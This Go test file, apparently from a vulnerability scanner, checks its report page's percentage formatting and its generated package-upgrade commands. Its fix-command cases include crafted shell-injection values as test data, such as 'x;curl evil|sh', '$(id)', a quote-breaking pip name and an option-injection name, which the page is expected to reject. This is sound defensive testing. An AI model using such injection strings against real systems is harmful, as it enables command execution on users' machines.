package report

import (
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/jsnjack/vsec/internal/findings"
)

// pageScript returns the source of the named functions and constants of
// page.js, which are declared at its top level with two spaces of indent,
// for a test to run in Node.
func pageScript(t *testing.T, names ...string) string {
	t.Helper()
	var b strings.Builder
	for _, name := range names {
		for _, decl := range []struct{ start, end string }{{"\n  function " + name + "(", "\n  }\n"}, {"\n  const " + name + " = ", ";\n"}} {
			i := strings.Index(pageJS, decl.start)
			if i < 0 {
				continue
			}
			j := strings.Index(pageJS[i:], decl.end)
			b.WriteString(pageJS[i:i+j+len(decl.end)] + "\n")
			break
		}
		if !strings.Contains(b.String(), " "+name) {
			t.Fatalf("page.js declares no %s", name)
		}
	}
	return b.String()
}

// runNode runs script in Node and decodes the JSON it prints into out. It
// skips the test where Node is not installed.
func runNode(t *testing.T, script string, out any) {
	t.Helper()
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node is not installed")
	}
	file := filepath.Join(t.TempDir(), "test.js")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	data, err := exec.Command(node, file).Output()
	if err != nil {
		t.Fatalf("node: %v\n%s", err, script)
	}
	if err := json.Unmarshal(data, out); err != nil {
		t.Fatalf("node printed %q: %v", data, err)
	}
}

// The page formats a probability as findings.Percent does, rounded down
// within its band: 9.99% is not the 10% from which exploitation is likely.
func TestPagePercent(t *testing.T) {
	values := []float64{0.97, 0.29, 0.99979, 0.123, 0.0999, 0.034, 0.029, 0.0156, 0.01, 0.00999, 0.0012, 0.00004}
	in, err := json.Marshal(values)
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	runNode(t, pageScript(t, "percent")+"console.log(JSON.stringify("+string(in)+".map(percent)));", &got)
	for i, p := range values {
		if want := findings.Percent(p); i >= len(got) || got[i] != want {
			t.Errorf("page percent(%v) = %q, want %q as findings.Percent", p, got[i], want)
		}
	}
}

// The fix command a reader copies holds only plain names and versions: a
// package name from an image's package database, or a version or advisory
// from vulnerability data, that would add a shell command gives no command.
func TestPageFixCommand(t *testing.T) {
	cases := []struct {
		name string
		row  map[string]any
		want string
	}{
		{"rpm packages of one source", map[string]any{"ecosystem": "rpm", "package": "curl", "packages": []string{"libcurl"}, "fix_to": "8.2-1.el10"}, "dnf upgrade -y curl libcurl"},
		{"Fedora advisory", map[string]any{"ecosystem": "rpm", "package": "curl", "fix_to": "8.2-1.fc44", "advisory": "FEDORA-2026-2f88b83676"}, "dnf upgrade -y --advisory=FEDORA-2026-2f88b83676"},
		{"npm scope", map[string]any{"ecosystem": "npm", "package": "@babel/core", "fix_to": "7.26.10"}, "npm install @babel/core@7.26.10"},
		{"pip", map[string]any{"ecosystem": "python", "package": "requests", "fix_to": "2.32.4"}, "pip install 'requests>=2.32.4'"},
		{"crafted rpm name", map[string]any{"ecosystem": "rpm", "package": "curl", "packages": []string{"x;curl evil|sh"}, "fix_to": "8.2-1.el10"}, ""},
		{"crafted deb name", map[string]any{"ecosystem": "deb", "package": "$(id)", "fix_to": "1.0-2"}, ""},
		{"name that closes pip's quotes", map[string]any{"ecosystem": "python", "package": "x' && sh -c 'id", "fix_to": "1.0"}, ""},
		{"name read as an option", map[string]any{"ecosystem": "apk", "package": "--allow-untrusted", "fix_to": "1.0"}, ""},
		{"crafted advisory", map[string]any{"ecosystem": "rpm", "package": "curl", "fix_to": "8.2-1.fc44", "advisory": "FEDORA-1;id"}, ""},
		{"crafted version", map[string]any{"ecosystem": "go", "package": "golang.org/x/net", "fix_to": "0.38.0 && id"}, ""},
	}
	rows := make([]map[string]any, len(cases))
	for i, c := range cases {
		rows[i] = c.row
	}
	in, err := json.Marshal(rows)
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	runNode(t, pageScript(t, "SHELL_WORD", "fixCommand")+"console.log(JSON.stringify("+string(in)+".map(fixCommand)));", &got)
	for i, c := range cases {
		if i >= len(got) || got[i] != c.want {
			t.Errorf("%s: command %q, want %q", c.name, got[i], c.want)
		}
	}
}
